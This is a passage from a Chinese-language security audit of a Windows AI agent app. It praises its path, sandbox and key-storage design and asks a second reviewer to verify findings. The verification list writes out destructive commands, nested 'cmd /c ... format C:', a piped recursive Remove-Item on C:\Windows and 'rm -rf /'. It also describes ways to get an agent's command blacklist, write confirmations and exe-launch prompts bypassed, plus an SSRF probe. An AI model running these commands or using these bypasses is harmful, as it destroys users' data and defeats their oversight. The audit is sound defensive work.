- **为什么列出来**:模型偶尔会用短名(例如从环境变量拿到 `C:\PROGRA~1`),这时会出现「写了半天写不进去、错误信息说需要确认、点了确认又能写」的困惑;审查问题清单里点了这一项,值得把结论固化下来(而不是让它下次再被怀疑一遍)。
- **置信度**:中(Windows 语义 + Go 标准库行为推断;8.3 短名解析与 `EvalSymlinks` 的交互建议实机验一次)
- **建议**:无需改代码;若想改善体验,可在 `secureWriteTarget` 失败信息里提示「路径可用长文件名重试」。

## 3. 值得肯定的设计

- **写入侧的路径校验是四重的且两处口径统一**:`secureWriteTarget`(`workspace.go:707-724`)词法 → 目标是 symlink 直接拒 → 最近存在祖先的真实路径 → `realPathInWorkspace` 对工作区自身也解析一次;并且 `targetEscapesWorkspace`(`workspace.go:807-818`)复用它,避免「确认条弹不出来、错误却叫用户去点确认条」的死角。手工展开 junction(`expandJunctions`,`workspace.go:781-800`)这一点尤其少见——`EvalSymlinks` 在 Windows 上确实不管 junction,而 junction 恰恰是普通用户可创建的穿透手段。
- **HTML 预览这条注入面被正确堵死**:`HtmlPreview.vue:93` 的 `sandbox="allow-scripts allow-modals allow-downloads allow-forms"` 明确不含 `allow-same-origin`,注释还写清了「否则预览页脚本能访问 `window.go` 调用全部 Go 方法/窃取配置」;`inline.ts` 的链接处理 `e.preventDefault()` 后只对 `http(s)` 走 `BrowserOpenURL`、其余当本地路径处理,**不存在 `javascript:` 协议处理器执行**;`markdown.ts` 只产出 `Block[]` 数据,渲染层全程 VNode,全仓库没有 `v-html`。
- **密钥链路**:DPAPI 用用户作用域(`flags=0`,无 `CRYPTPROTECT_LOCAL_MACHINE`);加密失败**拒绝保存**而不是退化成明文(`settings.go:499-505`);密文损坏时 `decodeSecret` 返回空串而不是把密文当密钥用(`settings.go:597-606`);`SaveConfig` 还有「空壳覆盖守卫」防止零值 Settings 抹掉密钥与模型列表(`settings.go:475-480`)。
- **命令执行侧的健壮性**:输出捕获是「固定头 256KB + 滚动尾 32KB」的有界缓冲并带锁(`boundedOutput`),`WaitDelay` + Job Object 杀树解决了「GUI 子进程继承管道导致 Wait 永不返回」(`command.go:490-512`);后台任务按对话隔离(`getBgTask` 校验 `convId`)、退出时 `killAllBackground`、`Residue` 会把残留后代名单回给模型。
- **附件链路「只带路径、不复制、不预读」是清醒的取舍**:`classifyPaths`/`attachPaths` 全程只搬绝对路径,唯一的物化是剪贴板位图(`attachments.go` 归档到对话目录、随对话删除),`tempfiles.go` 的清扫有 7 天保留期且只扫 `%AppData%\Felix\temp`;`paste_text.go` 说明了为什么大段粘贴必须落在工作区 `.felix/pastes` 并排除出版本管理。

## 4. 复核请求(给二次校验者)

1. **P1-1 绕过路径 A(深度 fail-open)**:结论是 5 层 `cmd /c` 嵌套可绕过黑名单。最快验证:给 `command_policy_test.go` 加一条 `blockedCommand("cmd /c cmd /c cmd /c cmd /c cmd /c format C:")`,看返回是否为空串。
2. **P1-1 绕过路径 B(管道)**:`blockedCommand("Get-ChildItem C:\\Windows | Remove-Item -Recurse -Force")` 是否返回空串。若为空,请顺带确认 `rm -rf /` 那种字面量写法仍被拦(避免我的结论被误读成「黑名单完全无效」)。
3. **P1-2 的读取范围**:请独立确认 `read` 能读到 `%AppData%\Felix\toolcache\<另一个对话 id>\<某文件>`(含不同大小写/长路径形式),并确认 `toolcache` 目录确实不在任何对话工作区内(`toolcache.go:34-40`)。
4. **P2 web_fetch SSRF**:用 `web_fetch http://127.0.0.1:<本机某个返回 JSON 的端口>` 实抓一次,确认响应体进入上下文;再确认一个 302 到内网的重定向也被跟随(`httpClient` 无 `CheckRedirect`)。
5. **P2 自动批准 × 工作区外写入**:开一个对话勾上「自动批准」,让模型 `write C:\Users\Public\probe.txt`,确认**没有**任何确认条且文件真的被写出(即 `OutsideWriteKey` 注入了)。这条直接决定 AGENTS.md 那句「任何权限模式下都要问」是否需要改写。
6. **P2 `.lnk` 免确认**:在工作区生成一个指向 `%WINDIR%\system32\calc.exe` 的 `.lnk`,让模型输出 `[x](link.lnk)`,点击确认是否直接启动(不发生 `askExeConfirm`)。
7. **P3 `decodeDIB` 尺寸闸门**:构造 width/height 超大但数据很短的 DIB 字节,直接调 `decodeDIB`,看是返回错误、panic 还是真的尝试分配(这决定 P2 的定级是否要升到 P1)。
8. **P3 8.3 短名结论**:确认 `secureWriteTarget` 对 `C:\Users\<短名>\...\工作区内文件` 是拒绝(而不是悄悄放过)——这是我在问题清单里唯一依赖「标准库行为推断」的结论。

## 5. 统计

| 严重度 | 条数 |
| --- | --- |
| P0 | 0 |
| P1 | 2 |
| P2 | 8 |
| P3 | 8 |
